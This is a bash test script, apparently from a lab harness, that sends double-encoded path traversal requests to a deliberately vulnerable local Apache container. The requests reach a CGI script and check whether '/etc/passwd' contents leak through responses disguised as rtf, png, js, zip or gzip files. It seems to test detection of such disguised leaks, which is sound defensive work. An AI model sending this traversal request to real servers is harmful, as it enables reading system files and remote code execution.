#!/bin/bash
PORT=8080
BASE="http://localhost:$PORT"
PASS=0
FAIL=0

ensure_apache() {
    docker start vuln_apache >/dev/null 2>&1 || true
    sleep 1
}

# wrap_get <name> <type> [query-extra] [http-version] [expect]
# Fetches wrap.cgi?type=<type> over raw TCP using the traversal path (the same
# request vector as the RCE). The response body is the marker-wrapped payload in
# the requested legitimate file type. Scoring: leak = root:x: decodable from the
# response (plain for mime/rtf/png/js/zip, gzip -dc for gzip).
wrap_get() {
    local name="$1"; local type="$2"; local extra="${3:-}"; local version="${4:-HTTP/1.1}"; local expect="${5:-yes}"
    local log="$DIR/$name.log"
    local path='/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/usr/local/apache2/cgi-bin/wrap.cgi'
    {
        printf 'GET %s?type=%s%s %s\r\n' "$path" "$type" "$extra" "$version"
        printf 'Host: localhost:%s\r\nConnection: close\r\n\r\n' "$PORT"
    } | tee "$DIR/$name.req" | net_send "$log" > "$log" 2>&1
    if [ "$type" = "gzip" ]; then
        check_gzip "$name" "$log" "$expect"
    else
        check "$name" "$log" "$expect"
    fi
}

# check_gzip <name> <log> [expect] — the gzip wrapper body follows the HTTP
# header block and may itself be chunk-encoded (HTTP/1.1 CGI output). Strip
# headers, de-chunk if needed, gunzip, and grep for the leak/FP signature.
check_gzip() {
    local name="$1"; local log="$2"; local expect="${3:-yes}"
    local leak=no
    python3 - "$log" <<'PYEOF' | grep -q "root:x:" && leak=yes
import sys, gzip, re
raw = open(sys.argv[1], "rb").read()
hdr, sep, body = raw.partition(b"\r\n\r\n")
if not sep:
    body = raw
if re.search(rb"Transfer-Encoding:\s*chunked", hdr, re.I):
    out = b""
    i = 0
    while i < len(body):
        j = body.find(b"\r\n", i)
        if j < 0:
            break
        size = int(body[i:j], 16)
        if size == 0:
            break
        out += body[j+2:j+2+size]
        i = j + 2 + size + 2
    body = out
sys.stdout.buffer.write(gzip.decompress(body))
PYEOF
    local res=FAIL
    if [ "$leak" = "$expect" ]; then
        res=PASS
        PASS=$((PASS+1))
    else
        FAIL=$((FAIL+1))
    fi
    echo "$res: $name (leak=$leak)"
    csv_row "$name" "$log" "$expect" "$leak" "$res"
}

finish() {
    echo ""
    echo "Results: $PASS passed, $FAIL failed"
    exit $FAIL
}

. "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/../netlib.sh"